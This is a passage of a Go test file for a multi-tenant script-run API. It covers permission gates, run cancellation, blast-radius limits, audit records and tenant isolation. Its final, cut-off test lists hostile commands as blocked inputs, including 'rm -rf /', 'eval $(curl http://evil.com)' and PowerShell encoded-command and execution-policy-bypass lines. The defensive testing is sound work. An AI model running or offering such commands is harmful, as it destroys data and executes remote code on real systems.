	storeRunScript(t, server, "test-tenant", "check", "1.0.0", "echo check\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "check")

	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	require.NoError(t, manager.RecordJobRejected(context.Background(), runID, jobs[0].JobID, jobs[0].ExecutionID, "unauthenticated"))

	jobsRec := getRunJobs(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, jobsRec.Code, jobsRec.Body.String())
	var jobsResp struct {
		Data []map[string]interface{} `json:"data"`
	}
	require.NoError(t, json.Unmarshal(jobsRec.Body.Bytes(), &jobsResp))
	require.Len(t, jobsResp.Data, 1)
	job := jobsResp.Data[0]
	assert.Equal(t, "failed", job["status"])
	assert.Equal(t, "rejected", job["result_code"])
	assert.Equal(t, "rejected by steward: unauthenticated", job["result_detail"])
	assert.Equal(t, "rejected by steward: unauthenticated", job["stderr"])
	assert.EqualValues(t, 1, job["exit_code"])
}

// TestGetRunJobs_DeduplicatedJobSaysWhy verifies that a second identical library
// script run for a device whose queue still holds the first run's execution reads
// back cancelled, and its job cancelled with result_code "deduplicated" and a
// result_detail that says why it did not run.
func TestGetRunJobs_DeduplicatedJobSaysWhy(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-dedup", TenantID: "test-tenant"}}
	server, _, queue := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "check", "1.0.0", "echo check\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	startStepRun(t, server, "test-tenant", execPrincipal.ID, "check")
	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "check")
	require.Equal(t, 1, queue.GetQueueDepth("device-dedup"), "the queue keeps only the first run's entry")

	runRec := getRun(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, runRec.Code, runRec.Body.String())
	var runResp APIResponse
	require.NoError(t, json.Unmarshal(runRec.Body.Bytes(), &runResp))
	runData, ok := runResp.Data.(map[string]interface{})
	require.True(t, ok, "GET response data must be an object")
	assert.Equal(t, "cancelled", runData["status"])

	jobsRec := getRunJobs(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, jobsRec.Code, jobsRec.Body.String())
	var jobsResp struct {
		Data []map[string]interface{} `json:"data"`
	}
	require.NoError(t, json.Unmarshal(jobsRec.Body.Bytes(), &jobsResp))
	require.Len(t, jobsResp.Data, 1)
	job := jobsResp.Data[0]
	assert.Equal(t, "cancelled", job["status"])
	assert.Equal(t, "deduplicated", job["result_code"])
	assert.Equal(t, "not run: the same script run was already queued for this device", job["result_detail"])
}

// ---- [REQUIRED TEST] Permission gates ---------------------------------------

// TestRunEndpoints_PermissionGates verifies that POST/DELETE require
// steward:execute-scripts and GET requires steward:read-scripts.
func TestRunEndpoints_PermissionGates(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-perm", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)

	readOnlyPrincipal := runPrincipal("read-only-caller", []string{"steward:read-scripts"}, "test-tenant")
	execOnlyPrincipal := runPrincipal("exec-only-caller", []string{"steward:execute-scripts"}, "test-tenant")
	execOnlyKey := NewTestKey(t, server, []string{"steward:execute-scripts"})
	storeRunScript(t, server, "test-tenant", "perm-test", "1.0.0", "echo perm\n")

	// POST /runs/command requires execute-scripts
	rec := postRunCommand(t, server, readOnlyPrincipal, map[string]interface{}{
		"target":  "all",
		"content": base64.StdEncoding.EncodeToString([]byte("echo hi")),
		"shell":   "bash",
	})
	assert.Equal(t, http.StatusForbidden, rec.Code, "POST /runs/command must require execute-scripts")

	// GET /runs/{run_id} requires read-scripts
	// Create a run first with exec key
	runID := startStepRun(t, server, "test-tenant", execOnlyPrincipal.ID, "perm-test")

	rec = getRun(t, server, execOnlyKey, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "GET /runs/{id} must require read-scripts")

	rec = getRunJobs(t, server, execOnlyKey, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "GET /runs/{id}/jobs must require read-scripts")

	// DELETE requires execute-scripts
	rec = deleteRun(t, server, readOnlyPrincipal, runID)
	assert.Equal(t, http.StatusForbidden, rec.Code, "DELETE /runs/{id} must require execute-scripts")
}

// ---- DELETE /api/v1/runs/{run_id} ------------------------------------------

// TestDeleteRun_Success verifies that DELETE on a non-terminal run returns 200
// and the run is cancelled.
func TestDeleteRun_Success(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-del", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "cleanup", "1.0.0", "echo cleanup\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	// Create a run
	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "cleanup")

	// Cancel it
	delRec := deleteRun(t, server, execPrincipal, runID)
	require.Equal(t, http.StatusOK, delRec.Code, "DELETE must return 200 for a non-terminal run; body: %s", delRec.Body.String())

	var delResp APIResponse
	require.NoError(t, json.Unmarshal(delRec.Body.Bytes(), &delResp))
	data, ok := delResp.Data.(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, true, data["cancelled"], "response must include cancelled: true")

	// Verify the run is durably cancelled via the read endpoint.
	getResp := getRun(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, getResp.Code)
	var runResp APIResponse
	require.NoError(t, json.Unmarshal(getResp.Body.Bytes(), &runResp))
	runData, ok := runResp.Data.(map[string]interface{})
	require.True(t, ok, "GET response data must be an object")
	assert.Equal(t, "cancelled", runData["status"], "run status must be 'cancelled' after DELETE")
}

// TestDeleteRun_NotFound verifies that DELETE on an unknown run returns 404.
func TestDeleteRun_NotFound(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := deleteRun(t, server, execPrincipal, "no-such-run-id")
	assert.Equal(t, http.StatusNotFound, rec.Code, "DELETE on unknown run must return 404")

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "NOT_FOUND", resp.Error.Code)
}

// TestDeleteRun_AlreadyTerminal verifies that DELETE on a completed run returns 409.
func TestDeleteRun_AlreadyTerminal(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-term", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "term-test", "1.0.0", "echo term-test\n")

	// Create and cancel a run (so it's in a terminal state)
	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "term-test")

	// Cancel it once
	require.Equal(t, http.StatusOK, deleteRun(t, server, execPrincipal, runID).Code)

	// Cancel it again — must return 409
	rec := deleteRun(t, server, execPrincipal, runID)
	assert.Equal(t, http.StatusConflict, rec.Code, "DELETE on terminal run must return 409")

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "ALREADY_TERMINAL", resp.Error.Code)
}

// ---- GET /api/v1/runs/{run_id} ----------------------------------------------

func TestGetRun_Found(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-get", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "get-test", "1.0.0", "echo get-test\n")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "get-test")

	rec := getRun(t, server, readKey, runID)
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())

	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	data, ok := resp.Data.(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, runID, data["run_id"])
}

func TestGetRun_NotFound(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	apiKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	rec := getRun(t, server, apiKey, "nonexistent-run")
	assert.Equal(t, http.StatusNotFound, rec.Code)
}

// ---- POST /api/v1/runs/command ----------------------------------------------

// TestIsExactScriptVersion [REQUIRED TEST]: only one exact canonical version names
// a script version a run-workflow route reads; "latest", a range, a "v" prefix, a
// padded number, build metadata or a path never does. An exact prerelease does.
func TestIsExactScriptVersion(t *testing.T) {
	for _, version := range []string{"latest", "v1.0.0", "1.0", "^1.0.0", "1.0.0+build", "../1.0.0", "01.0.0", "1/0", "1.0\x00", "1.0.", " 1.0.0", "1.0:0", ""} {
		assert.False(t, isExactScriptVersion(version), "%q", version)
	}
	for _, version := range []string{"1.0.0", "1.0.0-rc.1", "2.10.3"} {
		assert.True(t, isExactScriptVersion(version), "%q", version)
	}
}

func TestPostRunCommand_TwoStewardFanout(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "cmd-dev-1", TenantID: "test-tenant"},
		{ID: "cmd-dev-2", TenantID: "test-tenant"},
	}
	server, manager, queue := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rawContent := []byte("#!/bin/bash\necho hello")
	content := base64.StdEncoding.EncodeToString(rawContent)
	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", []string{"cmd-dev-1", "cmd-dev-2"})))
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())

	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID := resp.Data.(map[string]interface{})["run_id"].(string)
	assert.NotEmpty(t, runID)

	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 2)

	// Inline content must be in queue metadata
	for _, deviceID := range []string{"cmd-dev-1", "cmd-dev-2"} {
		queued := queue.PeekForDevice(deviceID)
		require.Len(t, queued, 1, "%s must have one queued execution", deviceID)
		assert.Equal(t, "#!/bin/bash\necho hello",
			queued[0].Metadata["inline_script_content"],
			"inline content must be in metadata for %s", deviceID)
	}
}

func TestPostRunCommand_InvalidBase64_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunCommand(t, server, execPrincipal, map[string]interface{}{
		"target":  "all",
		"content": "not-valid-base64!!!",
		"shell":   "bash",
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code)
}

func TestPostRunCommand_MissingContent_ReturnsBadRequest(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rec := postRunCommand(t, server, execPrincipal, map[string]interface{}{
		"target": "all",
		"shell":  "bash",
	})
	assert.Equal(t, http.StatusBadRequest, rec.Code)
}

// ---- [REQUIRED TEST] Blast-radius bound (Issue #3698) -----------------------

// TestPostRunCommand_ExceedsBlastRadius_Rejected is the primary [REQUIRED TEST]:
// a validly signed payload — correct signature, correct payload-signing credential,
// everything else legitimate — whose resolved Targets list exceeds the caller's
// tenant bound is rejected at submission. The signature being good is the whole
// point: a bound that only stops malformed or unsigned requests is not a bound.
func TestPostRunCommand_ExceedsBlastRadius_Rejected(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "blast-steward-1", TenantID: "test-tenant"},
		{ID: "blast-steward-2", TenantID: "test-tenant"},
		{ID: "blast-steward-3", TenantID: "test-tenant"},
	}
	server, _, queue := setupRunServer(t, stewards)

	blastStore := newTestBlastRadiusPolicyStore()
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "test-tenant", MaxTargets: ptrInt(2),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"test-tenant": {"test-tenant"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	targets := []string{"blast-steward-1", "blast-steward-2", "blast-steward-3"}
	rawContent := []byte("#!/bin/bash\necho hi")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))

	require.Equal(t, http.StatusBadRequest, rec.Code,
		"a validly signed payload over the tenant's blast-radius bound must be hard rejected; body: %s", rec.Body.String())
	assert.Contains(t, rec.Body.String(), "BLAST_RADIUS_EXCEEDED")

	for _, id := range targets {
		assert.Empty(t, queue.PeekForDevice(id), "a rejected-for-blast-radius dispatch must never reach the execution queue for %s", id)
	}
}

// TestPostRunCommand_ChildTenantNarrowerOverride_Enforced is the second [REQUIRED
// TEST]: a child tenant's narrower override is enforced even when the parent
// tenant's default would have allowed the request — direct proof of root-to-leaf
// inheritance, not just the raw cap.
func TestPostRunCommand_ChildTenantNarrowerOverride_Enforced(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "child-steward-1", TenantID: "client-1"},
		{ID: "child-steward-2", TenantID: "client-1"},
	}
	server, _, queue := setupRunServer(t, stewards)
	seedTenantTree(t, server) // real tenants: root > msp-a > client-1

	blastStore := newTestBlastRadiusPolicyStore()
	// Parent ("msp-a") allows up to 10 targets; child narrows it to 1.
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "msp-a", MaxTargets: ptrInt(10),
	}))
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "client-1", MaxTargets: ptrInt(1),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"client-1": {"root", "msp-a", "client-1"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "client-1")
	// Two targets: within the parent's default of 10, but over the child's own
	// override of 1 — this must be rejected only if the child's narrower value
	// (not the parent's) actually governs resolution.
	targets := []string{"child-steward-1", "child-steward-2"}
	rawContent := []byte("echo hi")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))

	require.Equal(t, http.StatusBadRequest, rec.Code,
		"the child tenant's narrower override must be enforced even though the parent's default would allow this request; body: %s", rec.Body.String())
	assert.Contains(t, rec.Body.String(), "BLAST_RADIUS_EXCEEDED")
	assert.Empty(t, queue.PeekForDevice("child-steward-1"))
}

// TestPostRunCommand_RejectedBlastRadius_AuditedAsBoundViolation is the third
// [REQUIRED TEST]: a rejected-for-blast-radius request still produces an audit
// record naming it as a bound violation, not silently dropped from the trail.
func TestPostRunCommand_RejectedBlastRadius_AuditedAsBoundViolation(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "audit-steward-1", TenantID: "test-tenant"},
		{ID: "audit-steward-2", TenantID: "test-tenant"},
	}
	server, _, _ := setupRunServer(t, stewards)

	blastStore := newTestBlastRadiusPolicyStore()
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "test-tenant", MaxTargets: ptrInt(1),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"test-tenant": {"test-tenant"},
	}))

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	targets := []string{"audit-steward-1", "audit-steward-2"}
	rawContent := []byte("echo audit-me")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))
	require.Equal(t, http.StatusBadRequest, rec.Code, "body: %s", rec.Body.String())

	require.NoError(t, server.auditManager.Flush(context.Background()))
	entries, err := server.auditManager.QueryEntries(context.Background(), &business.AuditFilter{TenantID: "test-tenant"})
	require.NoError(t, err)

	var found *business.AuditEntry
	for _, e := range entries {
		if e.Action == "operator_payload.dispatch" {
			found = e
			break
		}
	}
	require.NotNil(t, found, "a rejected-for-blast-radius dispatch must still produce an audit record")
	assert.Equal(t, business.AuditResultDenied, found.Result, "the audit record must name this a denial, not a silent no-op")
	require.NotNil(t, found.Details)
	reason, _ := found.Details["rejection_reason"].(string)
	assert.Contains(t, reason, "exceeds tenant bound", "the record must name the rejection as a blast-radius bound violation")
	// The payload is identified by a keyed digest, never stored verbatim.
	requireKeyedPayloadDigest(t, server, found, rawContent)
	assert.Equal(t, "13", found.Details["payload_bytes"],
		"the audit record must carry the payload byte length")
	assert.NotContains(t, found.Details, "payload",
		"the audit record must never carry the literal payload text")
}

// requireKeyedPayloadDigest asserts that entry names payload by the digest keyed with the
// controller secret, for the entry's tenant.
func requireKeyedPayloadDigest(t *testing.T, server *Server, entry *business.AuditEntry, payload []byte) {
	t.Helper()
	digest, keyID, err := controllerrun.NewPayloadDigester(server.GetSecretStore(), nil).
		Digest(context.Background(), entry.TenantID, payload)
	require.NoError(t, err)
	require.Equal(t, digest, entry.Details["payload_hmac_sha256"])
	require.Equal(t, keyID, entry.Details["payload_key_id"])
	require.NotContains(t, entry.Details, "payload_sha256")
}

// A dispatch whose digest key cannot be loaded is still audited, and says so.
func TestOperatorPayloadDispatchAudit_WithoutTheDigestKey(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	server.payloadDigester = controllerrun.NewPayloadDigester(nil, nil)
	server.emitOperatorPayloadDispatchAudit(context.Background(), "test-tenant", "caller",
		auditedPayload{content: []byte("echo hi")}, "cred", []string{"s-1"}, "run-1", business.AuditResultSuccess, "")

	details := dispatchAuditDetails(t, server, "test-tenant")
	assert.Equal(t, payloadDigestUnavailable, details["payload_hmac_sha256"])
	assert.NotContains(t, details, "payload_key_id")
	assert.Equal(t, "7", details["payload_bytes"])
	assert.Equal(t, "run-1", details["run_id"])
}

// ---- Tenant isolation (IDOR prevention) -------------------------------------

// TestRunEndpoints_TenantIsolation verifies that a principal in one tenant cannot
// read or cancel runs belonging to another tenant. GET and DELETE must return 404
// (not 403) to avoid leaking cross-tenant run existence.
func TestRunEndpoints_TenantIsolation(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "device-iso", TenantID: "test-tenant"}}
	server, _, _ := setupRunServer(t, stewards)

	// Create a run as the default test-tenant (tenantID = "test-tenant")
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "iso-test", "1.0.0", "echo iso\n")
	runID := startStepRun(t, server, "test-tenant", execPrincipal.ID, "iso-test")

	// A second tenant's API key (different tenantID) must not be able to read the run.
	// NewEphemeralTestKey allows specifying a tenantID.
	otherReadKey := NewEphemeralTestKey(t, server, []string{"steward:read-scripts"}, "other-tenant", 5*60*1000000000)
	rec := getRun(t, server, otherReadKey, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant GET must return 404")

	// Cross-tenant jobs listing must also return 404.
	rec = getRunJobs(t, server, otherReadKey, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant GET jobs must return 404")

	// Cross-tenant DELETE must return 404.
	otherExecPrincipal := runPrincipal("other-tenant-exec-caller", []string{"steward:execute-scripts"}, "other-tenant")
	rec = deleteRun(t, server, otherExecPrincipal, runID)
	assert.Equal(t, http.StatusNotFound, rec.Code, "cross-tenant DELETE must return 404")
}

// TestRunVisibleTo_AssuranceBoundary is a table-driven regression test for the
// runAccess helper (handlers_runs.go), migrated to ctxkeys.TenantScope
// (Issue #4335) confirming that the Assurance-based isolation gate is
// byte-for-byte equivalent to the deleted IsAdmin check:
//   - AssuranceBasic (admin) principal always sees the run regardless of tenant.
//   - AssuranceMachine (API key / relay-grant) principal sees only same-tenant runs.
//   - Relay-grant principals (AssuranceMachine) cannot see another tenant's run.
func TestRunVisibleTo_AssuranceBoundary(t *testing.T) {
	server := setupTestServer(t)
	run := &controllerrun.RunRecord{RunID: "r1", TenantID: "tenant-a"}

	cases := []struct {
		name    string
		scope   ctxkeys.TenantScope
		wantVis bool
	}{
		{
			// Admin callers (mTLS, root scope) have unrestricted access. In real
			// requests, scope comes from ctxkeys.TenantScopeKey — for admins that
			// is ctxkeys.NewRootScope() (unrestricted).
			name:    "AssuranceBasic_admin_any_tenant",
			scope:   ctxkeys.NewRootScope(),
			wantVis: true,
		},
		{
			name:    "AssuranceMachine_same_tenant",
			scope:   ctxkeys.NewTenantScope("tenant-a"),
			wantVis: true,
		},
		{
			name:    "AssuranceMachine_cross_tenant_hidden",
			scope:   ctxkeys.NewTenantScope("tenant-b"),
			wantVis: false,
		},
		{
			// Defense-in-depth: relay-grant scope (tenant-b scoped) must not see a
			// tenant-a run even if the grant's tenant were somehow wrong.
			name:    "relay_grant_cross_tenant_hidden",
			scope:   ctxkeys.NewTenantScope("tenant-b"),
			wantVis: false, // run.TenantID=tenant-a ≠ scope.Path()=tenant-b
		},
		{
			// Unset scope (plumbing bug — no explicit scope was ever established)
			// must be refused, never treated as unrestricted (Issue #4316/#4335).
			name:    "unset_scope_refused",
			scope:   ctxkeys.TenantScope{},
			wantVis: false,
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			got := server.runAccess(context.Background(), tc.scope, run, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed
			assert.Equal(t, tc.wantVis, got,
				"runAccess(scope=%+v, run{TenantID=%q})", tc.scope, run.TenantID)
		})
	}
}

// TestRunVisibleTo_SessionPrincipal_CrossTenantBlocked verifies the fix for Issue
// #3143: a session-authenticated principal has GlobalScope=true (set by middleware)
// even when scoped to a specific tenant. Before the fix, the GlobalScope flag caused
// runAccess to return true for any run regardless of the caller's tenant. After
// the fix, only the caller's ctxkeys.TenantScope (Issue #4335) governs access.
func TestRunVisibleTo_SessionPrincipal_CrossTenantBlocked(t *testing.T) {
	server := setupTestServer(t)

	// A web-session principal's scope, as middleware.go builds it (tenant-a scoped) —
	// GlobalScope is a permission-breadth flag, not a tenant-scope override.
	scope := ctxkeys.NewTenantScope("tenant-a")

	runOwnTenant := &controllerrun.RunRecord{RunID: "r-own", TenantID: "tenant-a"}
	runOtherTenant := &controllerrun.RunRecord{RunID: "r-other", TenantID: "tenant-b"}

	assert.True(t, server.runAccess(context.Background(), scope, runOwnTenant, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"session principal must see runs belonging to their own tenant")
	assert.False(t, server.runAccess(context.Background(), scope, runOtherTenant, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"session principal must NOT see runs belonging to a different tenant (Issue #3143)")
}

// ── [REQUIRED TEST] GlobalScope ⊥ Assurance independence (Issue #2787) ───────

// TestGlobalScope_IndependentOfAssurance proves that GlobalScope and Assurance
// are genuinely independent signals — not just relabeled versions of each other.
// A hypothetical future tenant-scoped-but-strongly-authenticated platform admin
// (Assurance=AssuranceStrong, GlobalScope=false, ImplicitAdmin=true) must be:
//   - Confined by the tenant-scope sites (runAccess returns false for cross-tenant)
//   - Still admitted by auth-strength-gated actions (hasPermission returns true via
//     ImplicitAdmin; requirePermission admits on AssuranceStrong-gated routes)
//
// This principal is not constructible by any current code path. The test proves
// that if such an account type were ever added, the two signals would correctly
// remain independent: the account would see only its own tenant's data but could
// still perform strongly-authenticated operations.
func TestGlobalScope_IndependentOfAssurance(t *testing.T) {
	// Hypothetical tenant-scoped implicit-admin principal with strong assurance —
	// not producible today. ImplicitAdmin: true reflects that permission breadth is
	// an explicit grant, not inferred from Assurance (ADR-025 Amendment 3).
	strongScoped := &Principal{
		ID:            "future-strong-scoped-account",
		Assurance:     session.AssuranceStrong,
		GlobalScope:   false,
		TenantID:      "tenant-a",
		ImplicitAdmin: true,
	}

	// Tenant-scope sites: GlobalScope=false confines the principal regardless of Assurance.
	server := setupTestServer(t)
	scope := ctxkeys.NewTenantScope("tenant-a")
	run := &controllerrun.RunRecord{RunID: "r-other", TenantID: "tenant-b"}
	assert.False(t, server.runAccess(context.Background(), scope, run, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"AssuranceStrong+GlobalScope:false principal must be tenant-confined by runAccess (cross-tenant run must be invisible)")
	assert.True(t, server.runAccess(context.Background(), scope, &controllerrun.RunRecord{RunID: "r-same", TenantID: "tenant-a"}, "GET /api/v1/runs/{run_id}") == tenantAuthAllowed,
		"AssuranceStrong+GlobalScope:false principal must see same-tenant runs")

	// Permission breadth: ImplicitAdmin passes regardless of GlobalScope.
	assert.True(t, server.hasPermission(strongScoped, "certificate:provision"),
		"ImplicitAdmin principal must pass hasPermission for any permission regardless of GlobalScope")
	assert.True(t, server.hasPermission(strongScoped, "rbac:create-role"),
		"ImplicitAdmin principal must pass hasPermission for strong-gated permissions regardless of GlobalScope")

	// requirePermission must admit the principal on an AssuranceStrong-gated route.
	admitted := false
	handler := server.requirePermission("certificate", "provision")(
		http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			admitted = true
			w.WriteHeader(http.StatusOK)
		}))
	req := httptest.NewRequest(http.MethodPost, "/", nil)
	req = req.WithContext(context.WithValue(req.Context(), principalContextKey, strongScoped))
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, req)
	assert.True(t, admitted,
		"ImplicitAdmin+GlobalScope:false principal must be admitted by requirePermission on a Strong-gated route (body: %s)", rec.Body.String())
}

// TestAuthRunAccess_DoesNotConsultGlobalScope proves the empty-tenant admission gate in
// authRunAccess (handlers_runs.go) keys off principal.Assurance, not principal.GlobalScope
// (Issue #3143 acceptance follow-up). GlobalScope is hardcoded true on every session
// principal by middleware.go, so gating admission on "!principal.GlobalScope" is a dead
// check for session principals — it can never fire regardless of whether the caller is
// genuinely entitled to operate with an empty tenant. Flip GlobalScope on both sides of
// the table below: only Assurance should determine the outcome.
func TestAuthRunAccess_DoesNotConsultGlobalScope(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)

	// GlobalScope=false (as a correctly-scoped session principal would be, absent the
	// middleware bug) must still be ADMITTED when Assurance is not machine-level —
	// admission for an empty-tenant caller depends on Assurance, not GlobalScope.
	humanNoTenant := &Principal{ID: "session-acct", Assurance: session.AssuranceBasic, GlobalScope: false, TenantID: ""}
	req := withPrincipal(httptest.NewRequest(http.MethodGet, "/api/v1/runs/whatever", nil), humanNoTenant)
	rec := httptest.NewRecorder()
	_, _, ok := server.authRunAccess(rec, req)
	assert.True(t, ok, "Assurance-based admission must admit a non-machine empty-tenant principal even with GlobalScope=false; body: %s", rec.Body.String())

	// GlobalScope=true (mirroring the middleware bug) must NOT rescue a machine
	// (API-key-style) principal with no tenant — it must still be rejected.
	machineNoTenant := &Principal{ID: "bugged-key", Assurance: session.AssuranceMachine, GlobalScope: true, TenantID: ""}
	req2 := withPrincipal(httptest.NewRequest(http.MethodGet, "/api/v1/runs/whatever", nil), machineNoTenant)
	rec2 := httptest.NewRecorder()
	_, _, ok2 := server.authRunAccess(rec2, req2)
	assert.False(t, ok2, "a machine-assurance empty-tenant principal must be rejected regardless of GlobalScope")
	assert.Equal(t, http.StatusUnauthorized, rec2.Code)
}

// ---- [REQUIRED TEST] Banned-pattern enforcement (C2) -------------------------

// TestRunCommandSingle_RejectsBannedPattern_ControllerSide verifies that
// POST /api/v1/runs/command returns HTTP 400 with BANNED_PATTERN for each
// prohibited command pattern (CLAUDE.md §Modules, execution path 3).
func TestRunCommandSingle_RejectsBannedPattern_ControllerSide(t *testing.T) {
	t.Parallel()
	server, _, _ := setupRunServer(t, nil)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	cases := []struct {
		name    string
		command string
	}{
		{"iex", "iex (Get-Content malicious.ps1 -Raw)"},
		{"Invoke-Expression", "Invoke-Expression $payload"},
		{"EncodedCommand", "powershell -EncodedCommand base64stuff"},
		{"ExecutionPolicyBypass", "powershell -ExecutionPolicy Bypass -File x.ps1"},
		{"bash-c", "bash -c 'rm -rf /'"},
		{"eval", "eval $(curl http://evil.com)"},
		{"python-c", "python -c 'import os; os.system(\"id\")'"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rawContent := []byte(tc.command)
			rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
				"target":  "id:steward-abc",
				"content": base64.StdEncoding.EncodeToString(rawContent),
				"shell":   "bash",
			}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", []string{"steward-abc"})))
			assert.Equal(t, http.StatusBadRequest, rec.Code,
				"command with pattern %q must return 400, body: %s", tc.name, rec.Body.String())

			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error, "must return an error object")
